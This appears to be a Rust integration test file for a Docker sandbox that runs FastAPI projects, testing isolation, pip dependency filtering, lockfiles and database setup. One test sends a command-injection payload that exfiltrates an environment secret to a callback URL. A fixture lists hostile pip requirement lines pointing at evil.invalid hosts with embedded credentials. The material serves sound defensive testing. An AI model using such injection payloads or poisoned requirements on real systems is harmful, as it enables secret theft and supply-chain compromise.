//! FastAPI sandboxes. The plans are written by hand, so that these tests are about the
//! sandbox alone.

use super::*;
use pc_core::{BuildPlan, ProjectConfig, Stack};

/// Tries TCP connections, a DNS lookup and counts default routes, as `PROBE` does.
const PROBE: &str = r#"
import json, socket, sys
out = {}
for target in sys.argv[1:]:
    host, port = target.rsplit(":", 1)
    try:
        socket.create_connection((host, int(port)), 3).close()
        out[target] = "CONNECTED"
    except OSError as error:
        out[target] = type(error).__name__
try:
    out["dns"] = socket.gethostbyname("example.com")
except OSError as error:
    out["dns"] = "failed " + str(error.errno)
routes = open("/proc/net/route").read().strip().split("\n")[1:]
out["defaultRoutes"] = sum(1 for line in routes if line.split("\t")[1] == "00000000")
print(json.dumps(out))
"#;

fn owned(names: &[&str]) -> Vec<String> {
    names.iter().map(|n| (*n).to_owned()).collect()
}

fn plan(files: &[&str], packages: &[&str], stubs: &[&str]) -> BuildPlan {
    BuildPlan {
        stack: Stack::Fastapi,
        entry: "app/main.py".to_owned(),
        asgi: Some("app.main:app".to_owned()),
        files: owned(files),
        excluded: 0,
        stub_modules: owned(stubs),
        placeholders: Vec::new(),
        packages: owned(packages),
        not_installed: BTreeMap::new(),
        env: BTreeMap::new(),
        services: Vec::new(),
    }
}

fn fastapi_spec(id: &str, root: &Path, plan: BuildPlan) -> SandboxSpec {
    SandboxSpec {
        id: id.to_owned(),
        instance: id.to_owned(),
        project: id.to_owned(),
        root: root.to_owned(),
        config: pc_analyzer::load_config(root).unwrap_or_else(|_| ProjectConfig::default()),
        plan,
    }
}

fn fixture_plan(stubs: &[&str]) -> BuildPlan {
    let mut plan = plan(
        &[
            "app/__init__.py",
            "app/main.py",
            "app/auth.py",
            "app/db.py",
            "app/schemas.py",
            "app/store.py",
            "app/routers/__init__.py",
            "app/routers/tools.py",
            "public/hello.txt",
        ],
        &["fastapi", "httpx", "jinja2", "pydantic", "uvicorn"],
        stubs,
    );
    for router in ["users", "orders", "admin"] {
        let file = format!("app/routers/{router}.py");
        if !stubs.contains(&file.as_str()) {
            plan.files.push(file);
        }
    }
    plan
}

const OTHER_ROUTERS: [&str; 3] = [
    "app/routers/users.py",
    "app/routers/orders.py",
    "app/routers/admin.py",
];

async fn start_plan(root: &Path, plan: BuildPlan) -> Result<Run, String> {
    let id = new_id();
    let cleanup = Cleanup(id.clone());
    let sink = Arc::new(MemorySink::default());
    let guard = guard();
    let spec = fastapi_spec(&id, root, plan);
    match Sandbox::start(spec, guard.clone(), sink.clone()).await {
        Ok(sandbox) => Ok(Run {
            id,
            sandbox,
            sink,
            guard,
            _cleanup: cleanup,
        }),
        Err(error) => Err(format!("{error:#}\n{}", log(&sink))),
    }
}

fn log(sink: &MemorySink) -> String {
    let events = sink.events();
    let lines = events.iter().filter(|(kind, _)| *kind == EventKind::Log);
    let lines: Vec<&str> = lines
        .filter_map(|(_, data)| data["line"].as_str())
        .collect();
    lines.join("\n")
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn a_fastapi_app_is_isolated_and_hardened_like_the_node_one() {
    let _shared = EVERYONE.read().await;
    let before = others().await;
    let run = start_plan(&fixture("vuln-fastapi"), fixture_plan(&[]))
        .await
        .unwrap();
    let app = format!("proofcell-{}-app", run.id);
    let ids = exec(
        &app,
        &[
            "sh",
            "-c",
            "id -un; id -g; ps 2>/dev/null; find /app -name '*.pyc'",
        ],
    )
    .await;
    assert!(ids.starts_with("app\n1000\n"), "{ids}");
    assert!(!ids.contains(".pyc"), "{ids}");
    let expected = Expected {
        probe: &["python", "-c", PROBE],
        user: "1000:1000",
        listening: "Uvicorn running on",
        variables: &[
            "APP_SECRET",
            "GPG_KEY",
            "HOME",
            "HOSTNAME",
            "INTERNAL_API_SECRET",
            "LANG",
            "PATH",
            "PORT",
            "PWD",
            "PYTHONDONTWRITEBYTECODE",
            "PYTHONUNBUFFERED",
            "PYTHON_SHA256",
            "PYTHON_VERSION",
            "SHLVL",
            "OLDPWD",
            "_",
        ],
    };
    assert_isolated_and_hardened(&run, before, &expected).await;
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn a_fastapi_command_injection_reaches_the_callback_listener() {
    let _shared = EVERYONE.read().await;
    let run = start_plan(&fixture("vuln-fastapi"), fixture_plan(&OTHER_ROUTERS))
        .await
        .unwrap();
    let base = run.sandbox.callback_url().unwrap();
    let body = serde_json::json!({
        "host": format!(
            "x; python -c \"import os, urllib.request as u; \
             u.urlopen('{base}/hit?c=' + os.environ['INTERNAL_API_SECRET'])\""
        ),
    })
    .to_string();
    let json = [("content-type", "application/json")];
    let response = run
        .sandbox
        .send(&request("POST", "/tools/ping", &json, Some(&body)))
        .await
        .unwrap();
    assert_eq!(response.status, 200, "{}", response.body);
    let callbacks = run.sandbox.drain_callbacks().await;
    assert_eq!(callbacks.len(), 1, "{callbacks:?}");
    let canary = run.sandbox.canaries()[0].value.clone();
    assert_eq!(callbacks[0].path, format!("/hit?c={canary}"));
    // The other routers were replaced by empty ones.
    assert_eq!(get(&run.sandbox, "/users/search?q=a").await.status, 404);
    destroy(&run.id).await.unwrap();
    assert_eq!(labelled(&run.id).await, Vec::<String>::new());
}

/// Lines that would make pip fetch or run something of the project's choosing, and one
/// package that only comes as source.
const REQUIREMENTS: &str = "--index-url https://index.evil.invalid/simple
--extra-index-url https://me:hunter2@extra.evil.invalid/simple
--find-links https://links.evil.invalid/
--trusted-host evil.invalid
git+https://me:hunter2@git.evil.invalid/x.git#egg=gitpkg
urlpkg @ https://url.evil.invalid/urlpkg.tar.gz
-e .
-r other.txt
-evil==1
fastapi==0.168.5 --install-option=--evil
docopt==0.6.2
";

const MAIN: &str = "import os
from fastapi import FastAPI
from app.other import router

app = FastAPI()
app.include_router(router)


@app.get('/die')
def die():
    os._exit(3)


@app.get('/ok')
def ok():
    return 'ok'
";

fn hostile_project(main: &str) -> tempfile::TempDir {
    project(&[
        ("requirements.txt", REQUIREMENTS),
        ("setup.py", "raise SystemExit('the project was installed')"),
        ("app/__init__.py", ""),
        ("app/main.py", main),
        (
            "app/other.py",
            "raise RuntimeError('this module is left out')",
        ),
    ])
}

fn hostile_plan() -> BuildPlan {
    plan(
        &["app/__init__.py", "app/main.py"],
        &["fastapi", "docopt", "gitpkg", "urlpkg", "-evil", "--pre"],
        &["app/other.py"],
    )
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn only_checked_names_reach_pip_and_a_package_needing_a_build_is_named() {
    let _shared = EVERYONE.read().await;
    let dir = hostile_project(MAIN);
    let run = start_plan(dir.path(), hostile_plan()).await.unwrap();
    let app = format!("proofcell-{}-app", run.id);
    let given = exec(
        &app,
        &[
            "sh",
            "-c",
            "cd /pc-deps; ls; cat requirements.txt constraints.txt",
        ],
    )
    .await;
    assert_eq!(
        given,
        "constraints.txt\nrequirements.txt\nfastapi\nuvicorn\nfastapi==0.168.5\n"
    );
    let log = log(&run.sink);
    for said in [
        "docopt is not installed: pypi.org has no wheel of it",
        "added uvicorn",
        "refused gitpkg",
        "refused urlpkg",
        "is not the name of a package",
        "an editable install is not done",
    ] {
        assert!(log.contains(said), "no `{said}`\n{log}");
    }
    for unwanted in ["evil.invalid", "hunter2"] {
        assert!(!log.contains(unwanted), "{log}");
    }

    // A request that ends the process: the app is brought back for the next one.
    assert!(
        run.sandbox
            .send(&request("GET", "/die", &[], None))
            .await
            .is_err()
    );
    assert_eq!(get(&run.sandbox, "/ok").await.status, 200);
    destroy(&run.id).await.unwrap();
    assert_eq!(labelled(&run.id).await, Vec::<String>::new());

    let needs_it = hostile_project(&format!("import docopt\n{MAIN}"));
    let message = start_plan(needs_it.path(), hostile_plan())
        .await
        .err()
        .expect("it cannot start");
    for said in [
        "No module named 'docopt'",
        "Not installed in the sandbox: docopt, gitpkg, urlpkg.",
    ] {
        assert!(message.contains(said), "{message}");
    }
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn a_fastapi_app_is_built_once_and_its_missing_files_are_named() {
    let _shared = EVERYONE.read().await;
    // As a factory, with a module found through the plan's PYTHONPATH.
    let main = "from pathlib import Path
from fastapi import FastAPI
from helper import measure

page = (Path(__file__).parent.parent / 'dist' / 'index.html').read_text()

def create_app():
    app = FastAPI()

    @app.get('/size')
    def size():
        return measure(page)

    return app
";
    let dir = project(&[
        ("requirements.txt", "fastapi==0.168.5\nuvicorn==0.58.0\n"),
        ("app/__init__.py", ""),
        ("app/main.py", main),
        (
            "lib/helper.py",
            "def measure(text):\n    return len(text)\n",
        ),
    ]);
    let wanted = || {
        let files = ["app/__init__.py", "app/main.py", "lib/helper.py"];
        let mut plan = plan(&files, &["fastapi"], &[]);
        plan.asgi = Some("app.main:create_app".to_owned());
        plan.env
            .insert("PYTHONPATH".to_owned(), "/app/lib".to_owned());
        plan
    };
    let message = start_plan(dir.path(), wanted())
        .await
        .err()
        .expect("it cannot start");
    for said in ["not in the sandbox: dist/index.html.", "\"placeholders\""] {
        assert!(message.contains(said), "{message}");
    }
    let mut built = wanted();
    built.placeholders = owned(&["dist/index.html"]);
    let run = start_plan(dir.path(), built.clone()).await.unwrap();
    assert_eq!(get(&run.sandbox, "/size").await.body, "0");
    let first = log(&run.sink);
    // The packages of the failed start are used again.
    assert!(first.contains("not installing again"), "{first}");
    assert!(!first.contains("pip install"), "{first}");
    drop(run);

    let owner = new_id();
    for again in [false, true] {
        let id = new_id();
        let _cleanup = Cleanup(id.clone());
        let sink = Arc::new(MemorySink::default());
        let mut spec = fastapi_spec(&id, dir.path(), built.clone());
        spec.instance = owner.clone();
        spec.project = owner.clone();
        let _sandbox = Sandbox::start(spec, guard(), sink.clone()).await.unwrap();
        let lines = log(&sink);
        assert!(!lines.contains("pip install"), "{lines}");
        if again {
            assert!(lines.contains("reusing the image"), "{lines}");
        }
        assert!(!dir.path().join("dist").exists(), "the project was changed");
    }
    remove_images(&owner, &owner).await.unwrap();
}

/// What the install user could write to would be what it could put in the app's way.
const WRITES: &str = "for dir in /usr/local /usr/local/bin /usr/local/lib/python3.13 \
    /usr/local/lib/python3.13/site-packages /bin /usr/bin /opt/pc; do
  if /usr/bin/touch $dir/pc-probe 2>/dev/null; then echo writable $dir; fi
done
command -v timeout; command -v sh";

/// Output of a command in a container made from `image` with a writable root, so that
/// only the permissions of the files can refuse.
async fn run_in(image: &str, user: &str, command: &str) -> String {
    let docker = docker();
    let name = format!("pc-test-{}", new_id());
    let _remove = RemoveContainer(name.clone());
    let body = ContainerCreateBody {
        image: Some(image.to_owned()),
        user: Some(user.to_owned()),
        cmd: Some(owned(&["/bin/sh", "-c", command])),
        labels: Some(test_label()),
        host_config: Some(HostConfig {
            network_mode: Some("none".to_owned()),
            ..Default::default()
        }),
        ..Default::default()
    };
    let options = CreateContainerOptionsBuilder::default().name(&name).build();
    docker.create_container(Some(options), body).await.unwrap();
    docker
        .start_container(&name, None::<StartContainerOptions>)
        .await
        .unwrap();
    let _ = docker
        .wait_container(&name, None::<WaitContainerOptions>)
        .next()
        .await;
    let options = LogsOptionsBuilder::default().stdout(true).build();
    let mut logs = docker.logs(&name, Some(options));
    let mut text = String::new();
    while let Some(Ok(chunk)) = logs.next().await {
        text.push_str(&String::from_utf8_lossy(&chunk.into_bytes()));
    }
    text
}

/// SQLAlchemy on the sandbox's Postgres, with a real address in proofcell.json that must not
/// arrive. setuptools brings a `.pth` file of its own, which has to be read.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn a_fastapi_app_reaches_its_database_and_pip_cannot_touch_the_system() {
    let _shared = EVERYONE.read().await;
    let main = "import os, sys
from fastapi import FastAPI
from sqlalchemy import create_engine, text

engine = create_engine(os.environ['DATABASE_URL'])
app = FastAPI()


@app.get('/db')
def db():
    with engine.connect() as connection:
        one = connection.execute(text('select 1')).scalar()
    return [one, os.environ['DATABASE_URL'], '_distutils_hack' in sys.modules]
";
    let real = r#"{"env":{"DATABASE_URL":"postgresql+psycopg://me:s3cret@db.example/prod"}}"#;
    let dir = project(&[
        (
            "requirements.txt",
            "fastapi==0.168.5\npsycopg[binary]\nsetuptools\nsqlalchemy\n",
        ),
        ("proofcell.json", real),
        ("app/__init__.py", ""),
        ("app/main.py", main),
    ]);
    let mut wanted = plan(
        &["app/__init__.py", "app/main.py"],
        &["fastapi", "psycopg", "setuptools", "sqlalchemy"],
        &[],
    );
    wanted.services = vec![ServiceSpec {
        kind: ServiceKind::Postgres,
        env: "DATABASE_URL".to_owned(),
        seed: None,
    }];
    let run = start_plan(dir.path(), wanted).await.unwrap();
    assert_eq!(
        get(&run.sandbox, "/db").await.body,
        "[1,\"postgresql+psycopg://proofcell:proofcell-fake@postgres:5432/app\",true]"
    );

    let events = run.sink.events();
    let (_, ready) = events
        .iter()
        .rfind(|(kind, _)| *kind == EventKind::Sandbox)
        .unwrap();
    let image = ready["image"].as_str().unwrap();
    let said = run_in(image, "1500:1500", WRITES).await;
    let lines: Vec<&str> = said.lines().collect();
    // Its own prefix is writable, which shows that the probe can tell.
    assert_eq!(lines[0], "writable /opt/pc", "{said}");
    assert_eq!(lines[1], "/usr/bin/timeout", "{said}");
    assert!(["/usr/bin/sh", "/bin/sh"].contains(&lines[2]), "{said}");
    assert_eq!(lines.len(), 3, "{said}");
    let said = run_in(image, "1000:1000", WRITES).await;
    assert!(!said.contains("writable"), "{said}");
    // Nothing that was installed stands before a folder of the system.
    let path = exec(&format!("proofcell-{}-app", run.id), &["printenv", "PATH"]).await;
    assert!(path.trim().ends_with(":/opt/pc/bin"), "{path}");
}

/// A project with a `uv.lock` of these packages, whose app tells which versions it runs with.
fn locked_project(packages: &[(&str, &str)]) -> tempfile::TempDir {
    let main = r#"from importlib.metadata import version
from fastapi import FastAPI
app = FastAPI()
@app.get("/version/{name}")
def installed(name: str):
    return version(name)
"#;
    let mut lock = "version = 1\n".to_owned();
    for (name, version) in packages {
        lock.push_str(&format!(
            "[[package]]\nname = \"{name}\"\nversion = \"{version}\"\n\
             source = {{ registry = \"https://pypi.org/simple\" }}\n"
        ));
    }
    project(&[
        ("app/__init__.py", ""),
        ("app/main.py", main),
        ("uv.lock", &lock),
    ])
}

/// The versions the app says it runs with, and what the result says is not the real thing.
async fn versions(run: &Run, names: &[&str]) -> (Vec<String>, String) {
    let mut versions = Vec::new();
    for name in names {
        let reply = get(&run.sandbox, &format!("/version/{name}")).await;
        versions.push(reply.body.trim_matches('"').to_owned());
    }
    let events = run.sink.events();
    let (_, ready) = events
        .iter()
        .rfind(|(kind, _)| *kind == EventKind::Sandbox)
        .unwrap();
    (versions, ready["mocked"].to_string())
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn a_lockfile_decides_the_versions_and_what_cannot_be_followed_is_said() {
    let _shared = EVERYONE.read().await;
    let files = ["app/__init__.py", "app/main.py"];
    let names = ["fastapi", "starlette", "pydantic", "markupsafe"];

    // MarkupSafe 2.1.1 is older than Python 3.13 and has no wheel for it.
    let dir = locked_project(&[
        ("fastapi", "0.115.0"),
        ("starlette", "0.38.6"),
        ("pydantic", "2.9.2"),
        ("pydantic-core", "2.23.4"),
        ("markupsafe", "2.1.1"),
    ]);
    let run = start_plan(dir.path(), plan(&files, &["fastapi", "markupsafe"], &[]))
        .await
        .unwrap();
    let (installed, mocked) = versions(&run, &names).await;
    assert_eq!(installed[..3], ["0.115.0", "0.38.6", "2.9.2"]);
    assert_ne!(installed[3], "2.1.1");
    let said = "markupsafe: ANOTHER VERSION than the 2.1.1 of uv.lock";
    assert!(mocked.contains(said), "{mocked}");
    assert!(!mocked.contains("NOT THOSE OF"), "{mocked}");

    // The same for pydantic-core, but this pydantic takes no other version of it.
    let dir = locked_project(&[
        ("fastapi", "0.110.0"),
        ("starlette", "0.36.3"),
        ("pydantic", "2.7.0"),
        ("pydantic-core", "2.18.1"),
    ]);
    let run = start_plan(dir.path(), plan(&files, &["fastapi"], &[]))
        .await
        .unwrap();
    let (installed, mocked) = versions(&run, &names[..3]).await;
    assert_ne!(installed[2], "2.7.0");
    let said = "package versions: NOT THOSE OF uv.lock";
    assert!(mocked.contains(said), "{mocked}");
}
